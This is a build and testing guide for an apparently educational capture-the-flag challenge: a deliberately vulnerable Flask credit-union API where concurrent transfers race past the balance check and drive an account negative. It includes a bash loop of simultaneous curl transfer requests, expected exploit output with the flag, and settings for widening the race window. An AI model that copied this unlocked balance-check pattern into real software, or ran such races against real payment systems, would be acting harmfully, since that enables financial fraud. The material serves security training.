# BUILD Instructions - NOISY_ECHIDNA Credit Union

This document provides complete instructions for building, deploying, and testing the challenge.

---

## Prerequisites

Choose one of the following:

### Option A: Docker (Recommended)
- Docker Engine 20.10+
- Docker Compose 2.0+

### Option B: Local Python
- Python 3.11+
- pip (Python package manager)

---

## Quick Start (Docker)

```bash
# 1. Navigate to challenge directory
cd echidna-credit-union

# 2. Build and start the container
docker-compose up --build

# 3. Access the challenge
# Open browser: http://localhost:5000
# Or use API: curl http://localhost:5000/api/account/dr_tachyglossus

# 4. Run exploit
python exploit.py

# 5. Stop the challenge
docker-compose down
```

---

## Detailed Build Instructions

### Docker Deployment

#### Build the Image

```bash
docker-compose build
```

This will:
- ✅ Use Python 3.11 slim image
- ✅ Install Flask and dependencies
- ✅ Copy application files
- ✅ Configure port 5000

#### Start the Challenge

```bash
# Start in detached mode (background)
docker-compose up -d

# Start with logs (foreground)
docker-compose up

# Rebuild and start
docker-compose up --build
```

#### Verify Deployment

```bash
# Check container is running
docker ps

# Check logs
docker-compose logs

# Test API endpoint
curl http://localhost:5000/api/account/dr_tachyglossus
```

Expected output:
```json
{
  "username": "dr_tachyglossus",
  "name": "Dr. Tachyglossus Aculeatus",
  "balance": 100.0,
  "account_number": "ECHIDNA-2024-001"
}
```

#### Stop the Challenge

```bash
# Stop containers
docker-compose down

# Stop and remove volumes
docker-compose down -v
```

---

### Local Python Deployment

#### Install Dependencies

```bash
# Create virtual environment (recommended)
python -m venv venv

# Activate virtual environment
# On Windows:
venv\Scripts\activate
# On Linux/Mac:
source venv/bin/activate

# Install requirements
pip install -r requirements.txt
```

#### Start the Application

```bash
python app.py
```

Expected output:
```
============================================================
🦔 NOISY_ECHIDNA Credit Union - Banking API
============================================================

Challenge: Exploit the race condition in /api/transfer
Goal: Achieve negative account balance

Accounts:
  • dr_tachyglossus: $100.00
  • spike_mcdigger: $50.00
  • admin: $10000.00

Starting server on http://localhost:5000
============================================================
 * Serving Flask app 'app'
 * Running on http://0.0.0.0:5000
```

#### Verify Application

Open browser to `http://localhost:5000` or:

```bash
curl http://localhost:5000
```

---

## Testing the Challenge

### Automated Testing (Exploit Script)

#### Install Exploit Dependencies

```bash
pip install requests colorama
```

#### Run the Exploit

```bash
python exploit.py
```

Expected behavior:
1. ✅ Connects to challenge server
2. ✅ Resets accounts to initial state
3. ✅ Displays initial balance ($100)
4. ✅ Launches 10 concurrent transfer requests
5. ✅ Shows progress of each thread
6. ✅ Achieves negative balance
7. ✅ Displays the flag

#### Successful Exploit Output

```
══════════════════════════════════════════════════════════════════
🦔 NOISY_ECHIDNA Credit Union - Race Condition Exploit
══════════════════════════════════════════════════════════════════

[*] Checking if server is running...
[+] Server is online!

[*] Resetting accounts to initial state...
[+] Accounts reset successfully

[*] Getting initial account balance...
[+] dr_tachyglossus: $100.00

══════════════════════════════════════════════════════════════════
[PHASE 1] EXPLOITATION - Launching Race Condition Attack
══════════════════════════════════════════════════════════════════

[*] Configuration:
    • From Account: dr_tachyglossus
    • To Account: spike_mcdigger
    • Transfer Amount: $30.00
    • Concurrent Threads: 10
    • Total Requested: $300.00

[*] Launching 10 concurrent transfer requests...

  [Thread  1] ✓ Transfer successful!
  [Thread  2] ✓ Transfer successful!
  [Thread  3] ✓ Transfer successful!
  [Thread  4] ✓ Transfer successful!
  [Thread  5] ✗ Transfer failed
  ...

══════════════════════════════════════════════════════════════════
[PHASE 2] RESULTS ANALYSIS
══════════════════════════════════════════════════════════════════

[*] Final Balance: $-20.00

╔═══════════════════════════════════════════════════════════════════╗
║              🎯 RACE CONDITION EXPLOITED!                         ║
╚═══════════════════════════════════════════════════════════════════╝

╔═══════════════════════════════════════════════════════════════════╗
║  FLAG{echidnas_dig_fast_and_race_conditions_execute_faster}      ║
╚═══════════════════════════════════════════════════════════════════╝

🦔 Challenge completed successfully!
```

### Manual Testing

#### Test Normal Transfer

```bash
curl -X POST http://localhost:5000/api/transfer \
  -H "Content-Type: application/json" \
  -d '{
    "from": "dr_tachyglossus",
    "to": "spike_mcdigger",
    "amount": 30.0
  }'
```

#### Test Concurrent Transfers (Bash)

```bash
# Launch 10 transfers simultaneously
for i in {1..10}; do
  curl -X POST http://localhost:5000/api/transfer \
    -H "Content-Type: application/json" \
    -d '{"from":"dr_tachyglossus","to":"spike_mcdigger","amount":30}' &
done
wait

# Check result
curl http://localhost:5000/api/account/dr_tachyglossus
```

#### Reset for Retry

```bash
curl -X POST http://localhost:5000/api/reset
```

---

## Troubleshooting

### Issue: Port 5000 Already in Use

**Solution:**

```bash
# Find process using port 5000
# On Linux/Mac:
lsof -i :5000

# On Windows:
netstat -ano | findstr :5000

# Kill the process or change port in docker-compose.yml:
ports:
  - "5001:5000"  # Use port 5001 instead
```

### Issue: Docker Build Fails

**Solution:**

```bash
# Clear Docker cache
docker system prune -a

# Rebuild without cache
docker-compose build --no-cache
```

### Issue: Exploit Script Doesn't Achieve Negative Balance

**Possible Causes:**

1. **Not enough concurrent requests**
   - Solution: Increase `NUM_THREADS` in exploit.py to 15-20

2. **Timing window too small**
   - Solution: Increase `time.sleep()` in app.py to 0.02 or 0.05

3. **Server not running with threading**
   - Solution: Verify `app.run(threaded=True)` in app.py

**Debug Steps:**

```bash
# Check how many transfers succeeded
curl http://localhost:5000/api/stats

# View transaction log
curl http://localhost:5000/api/transactions?username=dr_tachyglossus

# Reset and try with different parameters
curl -X POST http://localhost:5000/api/reset
```

### Issue: Cannot Connect to Server

**Solution:**

```bash
# Check if container is running
docker ps

# Check container logs
docker-compose logs

# Verify network
docker network ls

# Test connectivity
curl -v http://localhost:5000
```

---

## Configuration Options

### Adjusting Difficulty

Edit `app.py` to change the challenge difficulty:

```python
# Line ~90: Modify processing delay

# Easier (wider race window - 50ms)
time.sleep(0.05)

# Default (moderate - 10ms)
time.sleep(0.01)

# Harder (narrow window - 1ms)
time.sleep(0.001)

# Very Hard (realistic - no artificial delay)
# Remove or comment out time.sleep()
```

### Adjusting Initial Balances

Edit `app.py` to change starting balances:

```python
# Lines ~20-35: Modify account balances
accounts = {
    "dr_tachyglossus": {
        "balance": 100.00,  # Change this value
        ...
    },
    ...
}
```

### Adjusting Exploit Parameters

Edit `exploit.py` to change attack parameters:

```python
# Lines ~15-18
TRANSFER_AMOUNT = 30.0  # Amount per transfer
NUM_THREADS = 10        # Number of concurrent requests

# Increase for more aggressive attack
TRANSFER_AMOUNT = 50.0
NUM_THREADS = 20
```

---

## File Structure

```
echidna-credit-union/
├── app.py                  # Main Flask application
├── exploit.py              # Automated exploit script
├── requirements.txt        # Python dependencies
├── Dockerfile             # Docker image configuration
├── docker-compose.yml     # Docker Compose configuration
├── README.md              # Challenge overview
├── WALKTHROUGH.md         # Detailed solution guide
├── BUILD.md               # This file
└── templates/
    └── index.html         # Web interface
```

---

## Deployment Checklist

Before submitting or deploying:

- [ ] Docker image builds successfully
- [ ] Container starts without errors
- [ ] Web interface loads at http://localhost:5000
- [ ] API endpoints respond correctly
- [ ] Exploit script successfully captures flag
- [ ] Documentation is complete and accurate
- [ ] All files are included in submission

---

## Testing Checklist

Verify the following before submission:

### Functional Tests

- [ ] Landing page displays correctly
- [ ] All API endpoints respond
- [ ] Normal transfers work correctly
- [ ] Balance checks function properly
- [ ] Transaction history is recorded
- [ ] Reset endpoint works

### Exploitation Tests

- [ ] Race condition is exploitable
- [ ] Multiple concurrent requests succeed
- [ ] Negative balance is achievable
- [ ] Flag is returned when exploited
- [ ] Exploit script runs successfully
- [ ] Manual exploitation is possible

### Documentation Tests

- [ ] README is clear and complete
- [ ] WALKTHROUGH has step-by-step instructions
- [ ] BUILD instructions work as written
- [ ] All commands are correct
- [ ] Expected outputs match reality

---

## Performance Notes

- **Processing Delay:** The 10ms delay in transfers makes exploitation easier but isn't realistic
- **Thread Safety:** Python's GIL doesn't prevent this race condition
- **Scalability:** In-memory storage resets on restart (intentional for CTF)
- **Concurrency:** Flask runs with `threaded=True` to enable the vulnerability

---

## Security Note

This application is **intentionally vulnerable** for educational purposes. It should:

- ❌ **NEVER** be deployed to production
- ❌ **NEVER** be exposed to the public internet
- ❌ **NEVER** be used with real financial data
- ✅ **ONLY** be used in controlled CTF/training environments

---

## Support

If you encounter issues:

1. Check the Troubleshooting section above
2. Verify all prerequisites are installed
3. Review Docker/application logs
4. Test with the manual exploitation steps
5. Try adjusting difficulty parameters

---

🦔 Happy Hacking!
